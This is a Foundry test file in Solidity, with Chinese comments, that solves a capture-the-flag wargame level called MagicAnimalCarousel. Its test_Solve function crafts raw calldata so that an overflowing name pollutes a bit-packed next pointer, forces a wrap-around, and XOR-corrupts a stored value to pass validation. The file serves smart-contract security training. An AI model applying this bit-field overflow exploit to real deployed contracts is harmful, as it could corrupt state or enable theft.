// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {MagicAnimalCarouselFactory} from "../src/levels/MagicAnimalCarouselFactory.sol";
import {MagicAnimalCarousel} from "../src/levels/MagicAnimalCarousel.sol";

// Level 39: MagicAnimalCarousel —— 位域污染 + XOR 翻转 + 取模绕回
// ① setAnimalAndSpin("Echidna") 激活 crate 1
// ② changeAnimal("1234567890ffff", 1)：96 位编码 << 160 溢出，低 16 位(0xffff)污染 next 指针
// ③ setAnimalAndSpin("Pidgeon") 推进到 crate 65535，next = (65535+1) % 65535 = 1 绕回
// ④ validate 写 crate 1：高位已有值 → Goat 被 XOR 翻转 → 不再等于 Goat
contract Level39_MagicAnimalCarousel_Test is Test {
    address public player = makeAddr("player");
    MagicAnimalCarouselFactory public factory;
    MagicAnimalCarousel public instance;

    function setUp() public {
        factory = new MagicAnimalCarouselFactory();
        instance = MagicAnimalCarousel(factory.createInstance(player));
        assertEq(instance.currentCrateId(), 0);
        assertEq(instance.carousel(0), 1 << 160, "crate 0 should point to crate 1");
    }

    function test_Solve() public {
        vm.startPrank(player);

        // ① 激活 crate 1（写动物 + next=2）
        instance.setAnimalAndSpin("Echidna");
        assertEq(instance.currentCrateId(), 1, "should be at crate 1");

        // ② 12 字节名字（末尾 2 个 0xff 字节非 UTF-8，string 类型装不下 → 低级 call 构造 calldata）：
        //    96 位编码低 16 位 = 0xffff → << 160 后污染 next 指针位
        bytes memory payload =
            abi.encodePacked(uint256(64), uint256(1), uint256(12), hex"31323334353637383930ffff");
        (bool success,) = address(instance).call(abi.encodePacked(instance.changeAnimal.selector, payload));
        assertTrue(success, "changeAnimal call failed");
        assertEq((instance.carousel(1) >> 160) & 0xffff, uint256(0xffff), "next pointer should be polluted to 0xffff");

        // ③ 推进到 crate 65535，其 next = 65536 % 65535 = 1（绕回）
        instance.setAnimalAndSpin("Pidgeon");
        assertEq(instance.currentCrateId(), type(uint16).max, "should be at crate 65535");
        assertEq((instance.carousel(type(uint16).max) >> 160) & 0xffff, 1, "next should wrap back to 1");

        vm.stopPrank();

        // ④ validate：Goat 写入 crate 1 时被 XOR 翻转
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 39 not cleared"
        );
    }
}
